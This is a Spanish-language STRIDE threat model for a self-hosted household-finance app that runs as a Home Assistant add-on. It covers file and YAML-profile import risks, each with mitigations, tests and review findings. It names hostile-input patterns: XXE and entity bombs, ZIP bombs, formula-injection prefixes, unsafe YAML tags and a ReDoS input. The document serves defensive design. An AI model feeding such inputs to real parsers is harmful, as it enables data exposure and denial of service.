# Modelo de amenazas

> Lo mantiene el agente `seguridad`. Versión de la fase 0 (2026-12-19), revisada el 2026-12-20 con
> las decisiones del mantenedor (§8.1). Se revisa al cerrar cada
> fase y ante cualquier cambio en importación, autenticación, red, contenedor o CI. Alineado con
> `docs/SPEC.md` (versión de la fase 0), `docs/IMPORT_PROFILES.md` (esquema v1) y la sección de
> seguridad de `docs/DECISIONS.md` del 2026-12-19: tablas, columnas y rutas de módulo son las de
> SPEC §4 y §8 (`app/db`, `app/imports`, `app/prices`, `app/core/calc`, `app/web`, `app/ha`,
> `app/auth`, `app/api`). Si SPEC y este documento discrepan en un límite, manda el más
> restrictivo y se corrige el otro.

## 0. Cómo leer este documento

- **Probabilidad (P)** e **impacto (I)**: A (alta), M (media), B (baja). El riesgo resultante
  guía la prioridad; cualquier amenaza con P o I = A tiene que tener medida verificada antes de
  la versión 1.0.
- **Verificación**: `test` (pytest/hypothesis en `tests/`), `CI:<herramienta>`, `revisión`
  (agente `seguridad` en cada cambio) o `manual` (prueba en entorno real antes de publicar).
- **Fase**: fase de `docs/SPEC.md` en la que la medida debe estar implementada y verificada.
- Identificadores de amenaza: `<componente>-<letra STRIDE><n>` (por ejemplo `SUB-D1`).
- **[V]**: dato sobre un sistema externo (Home Assistant, Supervisor, navegadores, ASVS) que hay
  que verificar contra la documentación o una prueba real antes de implementar la medida.
- Niveles de acceso (D-11, 2026-12-20): `admin`, `viewer` y `guest` (portada sin datos; SPEC §9.1).
  En las tablas, **G** = `guest`.

## 1. Activos

| Activo | Confidencialidad | Integridad | Disponibilidad |
| --- | --- | --- | --- |
| Datos financieros del hogar (movimientos, posiciones, saldos, importes) | Alta | Alta | Media |
| Identidad de titulares, entidades y cuentas (nombres, IBAN parciales, porcentajes) | Alta | Alta | Baja |
| Descripciones de movimientos de cuenta corriente, contrapartes y categorías de gasto (pueden revelar salud, religión, afiliación política o sindical, hábitos) | Muy alta | Alta | Media |
| Qué instrumentos posee el hogar (ISIN/ticker y calendario de consultas) | Media (Alta si el proveedor lo liga a una clave de API del usuario) | — | — |
| Claves de API de proveedores de precios aportadas por el usuario | Alta | Media | Baja |
| Asignación de niveles de acceso (`admin`/`viewer`/`guest`) a usuarios de HA o locales | Media | Alta | Media |
| Token de Supervisor (`SUPERVISOR_TOKEN`; sin acceso a la API de Core, D-15 a) | Alta | Alta | Media |
| Opción del add-on `admins` y ligado nombre de usuario de HA → `X-Remote-User-Id` | Media | Alta | Baja |
| Credenciales y sesiones del modo independiente | Alta | Alta | Media |
| Clave de firma de sesiones/CSRF (`/data`) | Alta | Alta | Baja |
| Credenciales MQTT (proporcionadas por Supervisor) | Media | Media | Baja |
| Integridad de los cálculos (FIFO, TWR, XIRR, conciliación) | — | Alta | Media |
| Perfiles de importación del usuario | Baja (pueden contener datos personales, ver PER-I1) | Alta | Baja |
| Perfiles comunitarios del repositorio (D-09) | Baja (no deben contener datos personales, ver COM-I1) | Alta (los usan otros usuarios) | Baja |
| Reglas de categorización de ingresos y gastos | Media (suelen contener nombres de comercios o personas) | Media | Baja |
| Sesión de Home Assistant del usuario (mismo origen que el panel Ingress) | Alta | Alta | Media |
| Ficheros reales del mantenedor en `private/` | Muy alta | — | — |
| Reputación del proyecto y equipos de quien lo instala (cadena de suministro) | — | Alta | — |

## 2. Supuestos y fuera de alcance

Supuestos:

- El anfitrión (sistema operativo, Docker, Home Assistant OS/Supervisor) no está comprometido.
- En modo add-on, Supervisor y el proxy Ingress funcionan según su documentación. **Cambio del
  2026-12-20 (D-11):** cualquier usuario de HA puede abrir Caudal (`panel_admin: false`), y no
  todos son de confianza para ver los datos: Caudal autoriza cada petición según el nivel del
  usuario (`admin`, `viewer` o `guest`), con `guest` por defecto para todo usuario de HA que
  no sea administrador de Caudal. Los administradores de HA son de confianza plena (pueden
  configurar el add-on, leer `/data` mediante copias de seguridad, etc.).
- El acceso remoto a HA (Nabu Casa o el TLS propio de HA) ya va cifrado hasta HA; el tramo
  Ingress → add-on es la red interna de Supervisor.
- En modo independiente, el administrador expone el servicio en su red local, detrás de un proxy
  inverso con TLS que él controla o con el TLS propio opcional de Caudal (D-06). Exponerlo a
  Internet sin VPN ni proxy con autenticación propia se desaconseja expresamente (no hay MFA,
  D-02).
- Un fichero subido o un perfil compartido puede haberlo fabricado un atacante (por ejemplo, un
  "perfil para el banco X" publicado en un foro, o un fichero manipulado que llega por correo).

Fuera de alcance: compromiso del anfitrión, de Home Assistant o de otro add-on con privilegios de
red (`host_network`, `NET_ADMIN`); acceso físico al equipo; vulnerabilidades del navegador;
seguridad de los ordenadores donde el usuario guarda las exportaciones.

## 3. Diagrama de flujo de datos y límites de confianza

```mermaid
flowchart LR
  subgraph TB0["TB0 · Dispositivo del usuario (no confiable para el servidor)"]
    U["Navegador / app de HA"]
    F[("Ficheros descargados del banco\n+ XML Portfolio Performance")]
    P[("Perfiles YAML de terceros")]
  end

  subgraph TB1["TB1 · Home Assistant (solo modo add-on)"]
    HA["Frontend + API de HA\n(origen https://ha.local)"]
    ING["Proxy Ingress de Supervisor\n172.30.32.2"]
    SUP["API de Supervisor\n(services: mqtt)"]
    MQ["Broker MQTT\n(add-on Mosquitto u otro)"]
    BK[("Copias de seguridad de HA")]
  end

  subgraph TB2["TB2 · Contenedor Caudal (sin root, FS de solo lectura)"]
    APP["FastAPI + Jinja2\n(middleware de modo, CSRF, cabeceras)"]
    PARSE["Lectores de ficheros\n(proceso aislado con límites)"]
    PROF["Validador de perfiles\n(safe_load + pydantic)"]
    CALC["Motor de cálculo"]
    PRICE["Cliente de precios\n(lista blanca en código)"]
    MQC["Publicador MQTT\n(solo agregados)"]
    SCHED["APScheduler"]
  end

  subgraph TB3["TB3 · Volumen /data (persistente)"]
    DB[("SQLite caudal.db\n+ WAL")]
    KEY[("secret.key 0600")]
    PSEC[("provider_keys.json 0600\nclaves de API (D-16)")]
    TMP[("/data/tmp 0700\nficheros en curso")]
  end

  subgraph TB4["TB4 · Internet (no confiable)"]
    ECB["BCE (divisas)"]
    NAV["Proveedores de VL / cotizaciones\n(oficiales, no oficiales, con clave de API)"]
  end

  subgraph TB5["TB5 · Ecosistema de desarrollo"]
    GH["GitHub (repo público, Actions, GHCR)"]
    PYPI["PyPI / npm (vendorizado)"]
    PRIV[("private/ del mantenedor\n(solo local)")]
  end

  U -- "HTTPS + cookie de HA" --> HA
  HA -- "iframe mismo origen" --> ING
  ING -- "HTTP interno + X-Remote-User-*" --> APP
  U -. "modo independiente: HTTPS directo o vía proxy inverso" .-> APP
  F -- "multipart upload" --> APP
  P -- "subida YAML" --> APP
  APP --> PARSE --> APP
  APP --> PROF
  APP <--> DB
  APP --> KEY
  PARSE <--> TMP
  CALC <--> DB
  SCHED --> PRICE
  PRICE -- "HTTPS, solo ISIN/ticker" --> ECB
  PRICE -- "HTTPS, solo ISIN/ticker (+ clave de API si el proveedor la exige)" --> NAV
  PRICE --> PSEC
  SCHED --> MQC
  MQC -- "credenciales vía services" --> SUP
  MQC -- "MQTT: agregados + discovery" --> MQ
  MQ --> HA
  DB -. "/data incluido" .-> BK
  APP -- "exportación CSV/JSON/YAML" --> U
  GH -- "imagen firmada" --> TB2
  PYPI -- "dependencias con hash" --> GH
  PRIV -. "NUNCA cruza" .-x GH
  COMM[("Perfiles comunitarios\n(PR de terceros, D-09)")] -- "PR revisado + CI" --> GH
```

Límites de confianza y lo que cruza cada uno:

| Límite | Entrada | Control principal |
| --- | --- | --- |
| TB0 → TB1/TB2 | Peticiones HTTP, ficheros, perfiles | Autenticación (HA o local), CSRF, validación estricta, límites |
| TB1 (Ingress) → TB2 | HTTP interno con cabeceras de identidad | IP de origen = 172.30.32.2; cabeceras solo creíbles tras esa comprobación; nivel de acceso resuelto en servidor por `X-Remote-User-Id` (ING-E1) |
| Otros add-ons → TB2 | Conexiones directas por la red `hassio` | Rechazo por IP; puerto no publicado |
| TB2 → TB4 | Peticiones HTTPS salientes (ISIN/ticker y, en algunos proveedores, clave de API del usuario) | Lista blanca de dominios en código, sin redirecciones fuera de ella, validación de respuesta; clave nunca en logs (PRE-I2) |
| TB4 → TB2 | Precios, tipos de cambio | Esquema estricto, límites de tamaño, plausibilidad |
| TB2 → TB1 (Supervisor) | `GET http://supervisor/services/mqtt` con `SUPERVISOR_TOKEN` | Excepción cerrada SUP-1: solo add-on, solo `app/ha`, URL literal; token fuera del proceso lector (SUP-2) |
| TB2 → TB1 (MQTT) | Agregados | Solo agregados; credenciales de Supervisor; sin comandos entrantes |
| TB3 → copias | Base de datos completa y claves de API | Cifrado de copias de HA o del disco (D-01); exportaciones en claro con aviso y reautenticación (D-03 rechazada) |
| TB5 `private/` → repo | Nada | `.gitignore`, gitleaks, lista de términos local, revisión |
| Terceros → repo (perfiles comunitarios) | YAML de perfil y muestra inventada en un PR | Validación de esquema, detector de datos personales, gitleaks, revisión con CODEOWNERS; en la app entran como `unverified` (§4.12) |

## 4. STRIDE por componente

### 4.1 Subida e importación de ficheros (CSV, XLS, XLSX, HTML `.xls`, XML de Portfolio Performance)

Desde el 2026-12-20 el importador de Portfolio Performance es **opcional** (la carga inicial puede
venir de extractos y de proveedores de precios). Las medidas SUB-T1 y SUB-D4 siguen siendo
obligatorias mientras el importador exista; si una instalación lo desactiva, `/import/pp/upload`
no se registra (404), lo que reduce superficie. Los perfiles `kind: prices` (CSV de precios por
perfil) pasan por los mismos lectores y límites que el resto (ver PRE-T5).

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| SUB-T1 | XXE o expansión de entidades en el XML de Portfolio Performance o en las partes XML de un XLSX (lectura de `/data`, SSRF, bomba de entidades) | M/A | `defusedxml` para todo XML propio, también el lector XLSX propio (desde la fase 3 no se usa `openpyxl`); prohibido `xml.etree`, `xml.dom`, `lxml.etree` sin `resolve_entities=False, no_network=True, huge_tree=False` | test con XML con DTD/entidades externas/billion laughs que debe fallar limpio; CI:semgrep regla propia `caudal.no-stdlib-xml`; CI:bandit B313-B320, B405-B410 | 1 |
| SUB-D1 | Bomba de descompresión en XLSX (ZIP) | M/A | Antes de abrir: inspeccionar `zipfile.ZipFile.infolist()`: ≤ 1 000 entradas, tamaño descomprimido total ≤ 100 MiB, ratio por entrada ≤ 100; rechazar ZIP cifrados, ZIP64 anómalos y nombres con `..` o absolutos | test con bomba generada en el propio test (sin binarios en el repo); fuzzing hypothesis | 3 |
| SUB-D2 | Ficheros enormes, millones de filas o columnas, celdas gigantes, líneas sin salto | A/M | Límite de cuerpo HTTP en el servidor (20 MiB por defecto, configurable solo a la baja) aplicado en streaming antes de escribir en disco; ≤ 100 000 filas, ≤ 200 columnas, ≤ 4 096 caracteres por celda, `csv.field_size_limit(32768)`, ≤ 50 hojas por libro; abortar al superar, no truncar en silencio | test por cada límite; fuzzing hypothesis | 3 |
| SUB-D3 | Agotamiento de CPU/memoria por un fichero patológico o un fallo en `xlrd`, el lector XLSX o el parser HTML | M/M | Los lectores se ejecutan en un proceso hijo (`multiprocessing` con `spawn`) con `RLIMIT_AS` 1 GiB, `RLIMIT_CPU` 60 s y temporizador de pared; una importación a la vez por instalación | test de que un lector que se cuelga se mata y devuelve error; revisión | 3 |
| SUB-T2 | Fórmulas, macros o enlaces externos en XLS/XLSX | M/M | Leer solo valores (lector XLSX propio que no evalúa fórmulas; `xlrd` sin evaluación); nunca evaluar fórmulas; ignorar enlaces externos, objetos OLE y VBA; valores que empiezan por `=`,`+`,`-`,`@`,`\t`,`\r` se guardan como texto | test con XLSX de fórmula generado en el test | 3 |
| SUB-T3 | HTML disfrazado de `.xls` con `<script>`, `<iframe>`, eventos o `<meta refresh>` | A/M | Parser HTML sin ejecución ni red (`html.parser` de la biblioteca estándar o equivalente sin JS); se extrae solo texto de `<table>`; el HTML original nunca se sirve ni se renderiza | test con HTML hostil; revisión | 3 |
| SUB-S1 | Tipo falseado (extensión/`Content-Type` mentirosos) para desviar a un parser vulnerable | A/M | Tipo detectado por contenido: `PK\x03\x04` + `[Content_Types].xml` → XLSX; `D0 CF 11 E0 A1 B1 1A E1` → XLS (OLE2); `<` tras BOM/espacios con `<table` → HTML; texto decodificable → CSV; XML de PP por raíz `<client>`. El tipo debe coincidir con `file.type` del perfil; si no, error | test con extensiones cruzadas | 3 |
| SUB-T4 | Path traversal o inyección mediante el nombre de fichero subido | M/A | El nombre original nunca se usa como ruta; fichero temporal con nombre aleatorio (`secrets.token_hex`) en `/data/tmp` con permisos `0600`, borrado al terminar (también en error); el nombre original solo se guarda normalizado (≤ 255 caracteres, sin controles) y se muestra escapado | test; CI:semgrep regla `caudal.no-user-path` | 3 |
| SUB-T5 | Valores numéricos hostiles: `NaN`, `Infinity`, `sNaN`, `1E999999999`, miles de dígitos | M/A | Parser propio de importes según `formats` del perfil; rechazar exponentes, `NaN`/`Inf`; ≤ 18 dígitos enteros y ≤ 12 decimales; `decimal.localcontext` con `traps` de `InvalidOperation`, `Overflow` | test + hypothesis | 1 (PP) / 3 |
| SUB-T6 | Fechas y textos hostiles (fechas fuera de rango, caracteres de control, bidi `U+202E`, NUL) que confunden la vista previa | M/B | Cualquier fecha entre 1900-01-01 y hoy + 1 año (`E_DATE_RANGE`); las de operación (`date`, `as_of`) además ≤ hoy + 7 días; normalización NFC; eliminar controles C0/C1 salvo tab; marcar visualmente caracteres bidi | test | 3 |
| SUB-T7 | Integridad: fichero manipulado que introduce movimientos falsos o duplicados | M/A | Vista previa obligatoria (`import_batch.status = 'preview'`, filas en `import_row`) con recuentos por estado, totales por divisa y tipo, mapeo de tipos aplicado y aviso `W_DEDUPE_HIGH` (> 1 % de duplicados) que hay que reconocer; confirmación ligada a `batch_id` y `file_sha256`, en una sola transacción y todo o nada (ninguna fila `error`); reversión completa (`rolled_back`); conciliación con posiciones y extractos | test; criterios 3.3, 3.9 y fase 4 de SPEC §13 | 3 |
| SUB-D4 | Referencias XStream del XML de PP (`reference="../../.."`) con ciclos o profundidad extrema | M/M | Resolver referencias con profundidad ≤ 64, detección de ciclos y límite de elementos (≤ 2 000 000) y tamaño (≤ 50 MiB) | test con XML sintético cíclico | 1 |
| SUB-I1 | El fichero original (con datos reales) queda en disco o en copias | M/M | No conservar el original por defecto; solo hash y metadatos; `/data/tmp` excluido de copias | test de limpieza; revisión de `backup_exclude` del add-on | 3/5 |
| SUB-R1 | No queda constancia de quién importó qué | B/M | `import_batch.created_by`, `profile_sha256` y `file_sha256`; `audit_log` con `action = 'import.commit'`, `actor_kind`/`actor_id`, `object_id` del lote y `detail` sin importes, nombres ni contenido del fichero | test | 3 |
| SUB-D5 | ReDoS o coste superlineal con contenido del fichero **en el proceso padre**, fuera del sandbox de SUB-D3 (detección de tipo, asistente, coincidencia de perfiles): el temporizador de pared no lo protege | M/M | Toda expresión regular aplicada a contenido del fichero fuera del proceso lector debe ser lineal: sin cuantificadores anidados ni alternativas solapadas, con longitud acotada antes de aplicarla; preferir comparaciones literales o un analizador a mano | test de tiempo con entradas patológicas (≤ 50 ms con la entrada máxima) por cada expresión aplicada a contenido del fichero; revisión | 3 |
| SUB-D6 | Coste cuadrático del detector de traspasos y cargos (SPEC §6.6, fase 7) **en el proceso padre**: un fichero con miles de filas del mismo importe y divisa en pocos días (o ese mismo patrón ya guardado) hace que `find_matches` evalúe y guarde todos los pares; se ejecuta en cada vista previa, en cada `resolve`, en la confirmación (dentro de `BEGIN IMMEDIATE`) y en `GET /transfers/candidates` (nivel `viewer`) | M/A | Presupuesto fijo de pares evaluados por cálculo y tope de candidatos guardados por elemento (`AMBIGUOUS_SHOWN` + 1); si se supera, el resultado es «truncado» (`W_MATCH_TRUNCATED` / `W_SCAN_TRUNCATED`) y no se propone nada; tope **total** de movimientos guardados leídos por vista previa, no solo por consulta; un solo cálculo por petición en la pantalla | test de tiempo y memoria con 100 000 filas idénticas (≤ 1 s, memoria acotada) y con 20 000 movimientos guardados degenerados en la pantalla | 7 |
| SUB-T8 | **Texto hostil en la rejilla editable** (fase 8b, SPEC §6.7, §14.1 n.º 17): celdas del fichero, escritas o pegadas con fórmulas (`=`, `+`, `-`, `@`), HTML/JS, caracteres de control C0/C1, sustitutos sueltos, `U+2028/2029` o bidireccionales, mostradas en la rejilla y en el panel de diff, o copiadas al portapapeles y pegadas en una hoja de cálculo | M/A | El texto nunca se evalúa (ni fórmula, ni plantilla, ni regex, ni ruta); se pinta con `textContent` (`paintText`: controles como símbolos, bidi marcados); configuración con `tojson` en `<script type="application/json">`; el diff no lleva valores (solo hoja, clave, código, campo, columnas y mensaje traducido); `clean_edit_text` rechaza C0/C1, sustitutos y `U+2028/2029` (`E_GRID_CELL_CHARS`) y convierte `\t`/`\n` en espacio; `copy_guard` (Python) y `copyGuard` (JS) con la misma tabla `tests/fixtures/copy_guard_cases.json` | `tests/web/test_grid_templates.py`, `tests/e2e/test_grid.py` (sin elementos ni scripts nuevos en el DOM), `tests/imports/test_grid.py`; revisión §8.11 (F10-M3: `-1+…` no se protege; F10-B2: `U+007F`) | 8b |
| SUB-D7 | **Coste y abuso de la revalidación** (fase 8b, §14.1 n.º 18): peticiones de edición grandes o seguidas, pegados enormes, buscar y reemplazar repetido, rejillas al límite; trabajo en el proceso web (`apply_ops`) o dentro de `BEGIN IMMEDIATE` (ensamblado) | M/M | Límites de §6.7.2 (4 MiB en streaming, 5 000 operaciones, 50 000 celdas, 2 000 filas creadas, 500 caracteres por celda, 2 MiB/2 000 líneas por pegado, 50 000 filas editables (el lector admite 100 000) y 32 MiB de rejilla); presupuesto `max_work`; `parse_tsv` lineal; extracción e interpretación en el hijo aislado (`spawn`, `RLIMIT_AS`, `RLIMIT_CPU`, pared, un lector por instalación); cerrojo por lote (`E_GRID_BUSY`); ninguna transacción abierta mientras corre el hijo; escritura con compare-and-swap sobre `grid_version` | tests de límites exactos (criterio 6), `E_GRID_BUSY`, hijo muerto sin cambios; medidas propias §8.11 (F10-M1: 25 s de CPU con un `replace` repetido; F10-M2: 6,7 s de `BEGIN IMMEDIATE` con 99 000 filas) | 8b |
| SUB-T9 | **Integridad de lo importado tras editar** (fase 8b, §14.1 n.º 19): una edición oculta o altera operaciones; dos pestañas se pisan; una reimportación duplica filas corregidas u oculta, por una lápida, un movimiento legítimo | M/A | Solo `admin` edita (`A` en la ruta y `require_admin` en el servicio; `viewer`/`guest` reciben el 403 genérico antes de mirar el lote); CSRF en cabecera; concurrencia optimista (`E_GRID_STALE`, también al confirmar con `grid_version`); `edited_row` en los movimientos y `edit_counts` en el historial; lápida = SHA-256 de `["edit", kind, account_id, record_sha, record_ord]` (ligada a la cuenta del lote, al lote por FK `ON DELETE CASCADE` y borrada al revertir); la fila con lápida se ve como `duplicate` con `W_ROW_EDITED_EARLIER` en la vista previa (nunca se oculta en silencio); `import.grid_edit` en `audit_log` con recuentos | `tests/imports/test_grid_service.py` (ejemplos B y C, reimportación con hypothesis, reversión), `tests/api/test_grid_api.py` (niveles, CSRF, lotes cerrados y de prueba) | 8b |
| SUB-D8 | **Coste de buscar posibles duplicados** (1.0.2, SPEC §6.6.9), con el patrón de SUB-D6: miles de filas iguales salvo en la puntuación, o que el banco distingue por su identificador, frente a otros tantos movimientos guardados; se calcula en la vista previa, en `resolve` y al confirmar (dentro de `BEGIN IMMEDIATE`) | M/A | Coste lineal: cada movimiento sale una vez de la cola de su casilla; como mucho 200 000 movimientos leídos y 20 000 parecidos; por encima no se busca y se avisa (`W_POSSIBLE_TRUNCATED`), sin omitir ninguna fila; los textos solo se comparan para las parejas que se muestran | `tests/imports/test_possible_duplicates.py` (100 000 filas contra 20 000 movimientos en cinco casos degenerados) | 1.0.2 |
| SUB-D9 | **Coste de la estimación del presupuesto** (1.1, SPEC §16.3.2 a §16.3.7), con el patrón de SUB-D6: miles de cargos de un mismo pagador, o miles de pagadores frente a cientos de partidas; se calcula en el proceso web y lo piden el presupuesto, la previsión, los repetidos y las observaciones | M/A | Coste casi lineal por pagador; índices por fecha, importe y categoría con un tope de 200 000 parejas (`MATCH_PAIR_BUDGET`), por encima del cual no se empareja más y la pantalla avisa (`truncated`); un solo análisis por generación de datos y uno a la vez (`BudgetEstimates._building`), nunca con una sesión de base de datos abierta | `tests/calc/test_budget_cost.py` (100 000 filas; 5 000 pagadores × 500 partidas, con importes distintos e iguales; 500 partidas de un pagador con 50 000 cargos; 500 que empiezan más tarde, y 500 con «A qué sustituye», frente a 5 000 comercios), `tests/budget/test_estimates.py` (nueve peticiones a la vez, un cálculo) | 1.1 |
| SUB-D10 | **Coste de los informes de carteras** (1.1, SPEC §16.4): una cartera de cientos de posiciones con compra mínima, cuya venta propuesta reparte el dinero cada vez, o un histórico de precios de terceros con un precio casi cero que obliga a buscar entre millones de unidades | M/M | Como mucho 25 posiciones con venta calculada (se dice cuántas faltan); el rebalanceo se guarda hasta la siguiente escritura y se calcula de uno en uno; las unidades que caben se buscan por mitades. La carga de históricos usa el límite de 20 MiB y los lectores de siempre, solo `admin`. Riesgo residual, bajo: con 500 posiciones y compra mínima, quien lance a la vez más de 40 peticiones tras una escritura ocupa los hilos unos segundos | `tests/calc/test_allocation.py`, `tests/portfolios/test_planning.py` | 1.1 |
| SUB-D11 | **Coste de comparar textos de recibos** (1.1.2, SPEC §16.3.15): muchos cargos del mismo importe con textos largos y distintos obligan a comparar parejas en cada cálculo del presupuesto | M/M | 100.000 parejas como mucho para preguntar y otras tantas para unir, en cada cálculo; 200 textos por importe y los 24 últimos de cada recibo; primero, los importes con menos textos; 30 preguntas en pantalla. Agotado el tope no se pregunta más, y el presupuesto se calcula igual | `tests/calc/test_alike.py` | 1.1.2 |
| SUB-T10 | **Pérdida silenciosa por la memoria de duplicados** (`import_same_row`, 1.0.2): un «es el mismo» equivocado, o respondido en otra vista previa abierta, omite un movimiento real en este extracto y en los siguientes | M/M | Nada preseleccionado; la memoria solo vale mientras exista el movimiento al que remite y ninguna otra fila lo sea; las filas omitidas por ella se listan (hasta 200, con el total a la vista) y se pueden corregir; lo respondido en una vista previa manda sobre lo recordado; otra cantidad de participaciones no forma pareja; revertir el lote borra lo suyo; la tabla guarda huellas, no textos | `tests/imports/test_possible_duplicates.py` (dos vistas previas, corrección, reversión) | 1.0.2 |

#### Estado tras la revisión de cierre de la fase 3 (agente `seguridad`, 2026-12-20)

Implementado y verificado por tests: SUB-D1 (inspección del ZIP antes de abrir y lectura acotada por
parte, `app/imports/readers/xlsx.py`), SUB-D2 (límites de `Limits` en todos los lectores), SUB-D3
(`app/imports/sandbox.py`: `spawn`, `RLIMIT_CPU`, `RLIMIT_AS` en Linux, temporizador de pared,
`flock` de un lector por instalación, resultado JSON sin `pickle` revalidado en el padre), SUB-T1 y
SUB-D4 (`defusedxml` con `forbid_dtd=True`, resolvedor `app/imports/pp/refs.py` acotado), SUB-T2
(fórmulas nunca evaluadas), SUB-T3 (`html.parser`, solo texto de `<table>`), SUB-S1
(`readers/sniff.py` y comprobación frente a `file.type`), SUB-T4 (`app/imports/tmpfiles.py`), SUB-T5,
SUB-T6, SUB-T7, SUB-R1 y SUP-2 en el proceso lector (entorno filtrado con test).

Desviaciones y pendientes:

- SUB-D5 **corregido** (alto, A-1): `_PP_ROOT` de `readers/sniff.py` tenía backtracking exponencial.
  Ahora `_is_pp_root` recorre el prólogo (declaración, comentarios con `bytes.find`, máximo 2 000
  comentarios de 2 000 bytes) sin retroceso. Prueba:
  `tests/imports/test_regex_timing.py::test_sniff_prolog_is_linear_and_still_recognised` (con
  `b"<!---->" * 1170` y otros, < 0,1 s) y `test_sniff_still_recognises_client_after_prolog_and_comments`.
- SUB-D5 **corregido** (medio, M-1): `_NUM_LIKE` de `assistant.py` sin solapamiento y texto acotado a
  64 caracteres. Prueba: `test_assistant_number_shape_is_linear_and_capped` (celdas de 4 096
  caracteres) y `test_assistant_number_shape_semantics`. `_NUMBER_RE` de `readers/_common.py` también
  se reescribió sin solapamiento. Prueba genérica: `test_every_regex_is_linear_on_pathological_text`
  recorre todas las expresiones compiladas de `app/imports/` con entradas patológicas (< 0,1 s).
- SUB-D3/B-1: el padre revalida en `decode_workbook` el tamaño de cada celda (`max_cell_chars`) y el
  número de rangos combinados (≤ filas × columnas y ≤ 100 000), y cualquier fallo de `json.loads`
  (`ValueError`, `RecursionError`) es `ReaderKilled`. Pruebas en `tests/imports/test_sandbox.py`.
- SUB-T1: la verificación con `openpyxl.xml.DEFUSEDXML` ya no aplica: la app no usa `openpyxl`
  (lector XLSX propio sobre `defusedxml`); la dependencia (y `types-openpyxl`) se ha retirado de
  `pyproject.toml` y del lock. La regla `caudal.no-stdlib-xml` se cubre con `banned-api` de ruff
  (TID251) y bandit; `caudal.no-user-path` existe desde esta revisión (§5.4).
- SUB-I1 y criterio 12: el borrado del temporal en cada importación está probado; el barrido de
  arranque (`TmpFiles.purge`) y la caducidad de vistas previas (`Importer.expire_previews`, que guarda
  textos del fichero en `import_batch.state` e `import_row.payload`) están sin conectar: fase 5.
- SUB-D3: el proceso lector solo está limitado en recursos; con un fallo explotable de `xlrd` o del
  parser podría leer `/data` y abrir conexiones de red (ver R-10). El `Sandbox` del servicio es un
  protocolo: la fase 5 debe instanciar siempre `ReaderSandbox` y tener un test que lo compruebe.

#### Segunda revisión de la fase 3 (agente `seguridad`, 2026-12-20, commit `1587f29`)

A-1, M-1, M-2, B-1, B-5, B-6, B-7 y B-8 verificados como corregidos y con test. Lo nuevo:

- PER-S1, vista previa `trial`: solo `Importer.preview(..., trial=True)` admite un perfil
  `unverified`; `propose_profiles` sigue filtrando `verified`; `commit` exige perfil `verified` con
  la misma huella (`_require_verified`); `verify_profile` exige una vista previa de prueba de ese
  perfil, con la misma huella, hecha por una persona, sin errores y no caducada. Corregido tras la
  revisión: `_require_verified` también rechaza un lote de perfil cuyo `profile_id` quedó a `NULL`
  (test `test_a_trial_is_never_committed_once_its_profile_is_deleted`).
- Precios sustituidos (`price_replaced`): guarda solo el precio público anterior (precio, divisa,
  origen, proveedor, fecha de descarga, lote anterior), sin posiciones ni datos personales; se borra
  al revertir el lote y en cascada con el lote o el instrumento.
- Reversión de Portfolio Performance: solo borra las cuentas e instituciones que el propio lote creó
  (`import_batch.state`) y que siguen vacías. Pendiente (bajo, latente): `account` e `institution` no
  usan `AUTOINCREMENT`, así que un identificador puede reutilizarse si se borra la cuenta y se crea
  otra; hoy no hay borrado de cuentas. Antes de añadirlo, usar `AUTOINCREMENT` o guardar en la cuenta
  el lote que la creó.
- REP-I2: `scripts/check_versioned_extensions.py` en CI. Corregido tras la revisión: la lista
  incluye también `.html`, `.htm`, `.tsv`, `.txt`, `.json`, `.xlsm`, `.xlsb`, `.ofx`, `.qif`, `.zip`
  y `.gz`; en `profiles/community/` solo se admiten `sample.csv|html|txt` y `expected.json`, y fuera
  de ahí solo `docs/providers/funds_sample_60.csv` y `demo/expected/pp_reference.json`. Bandit
  analiza también `scripts/` en CI.
- Pendiente (bajo): la regla `caudal.no-user-path` no detecta rutas compuestas con `/` ni las que
  pasan por variables intermedias; ampliarla (modo `taint`) antes de la fase 5.

### 4.2 Perfiles de importación compartidos (YAML)

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| PER-E1 | Deserialización arbitraria (`!!python/object`) | B/A | Solo `yaml.safe_load` (mejor: cargador propio derivado de `SafeLoader`) | CI:ruff S506, CI:bandit B506, CI:semgrep; test con etiqueta Python que debe fallar | 3 |
| PER-D1 | Bomba YAML por anclas y alias (billion laughs), anidamiento profundo | M/M | UTF-8 y ≤ 64 KiB antes de parsear; cargador derivado de `SafeLoader` que **rechaza anclas, alias, etiquetas, claves de fusión (`<<`)** y claves duplicadas; profundidad ≤ 10; ≤ 2 000 escalares (IMPORT_PROFILES §17) | test con bomba de alias, con clave duplicada y con anidamiento | 3 |
| PER-D2 | ReDoS si el esquema admitiera expresiones regulares | M/M | Versión 1 sin regex ni comodines: todas las comparaciones son literales sobre texto normalizado (IMPORT_PROFILES §2). `ignore_rows` y `positions.cash_rows` admiten `equals`, `starts_with`, `contains` o `empty: true`; `types.rules`, `equals`, `starts_with` o `contains` (≤ 100 caracteres); `match.cells`, `equals` o `starts_with`. Coste lineal en la longitud de la celda (≤ 4 096). Si en el futuro se admiten, solo con `google-re2` (tiempo lineal), longitud ≤ 200 y sin retroreferencias | revisión del esquema; test | 3 |
| PER-T1 | Campos que abren superficie: rutas, URL, código, plantillas, formatos `str.format` | B/A | pydantic `extra="forbid"`, `strict=True`, `hide_input_in_errors=True`, modelos inmutables; tipos cerrados (`Literal`/`Enum`); cadenas sin caracteres de control y ≤ 256 caracteres salvo límites menores por clave (`name` ≤ 80, reglas de tipo ≤ 100, `match.headers` ≤ 200); listas ≤ 200 salvo `types.rules` ≤ 500 y límites menores por clave; `formats.date` es una **lista de 1 a 4 formatos**, cada uno solo con las directivas `%d %m %Y %y %b %B %H %M %S` y los literales espacio, `/ - . , : T`; ningún texto del perfil se usa como ruta, URL, patrón ni plantilla (`str.format`, `format_map`, `%`, Jinja) | test de esquema por campo; hypothesis sobre el validador | 3 |
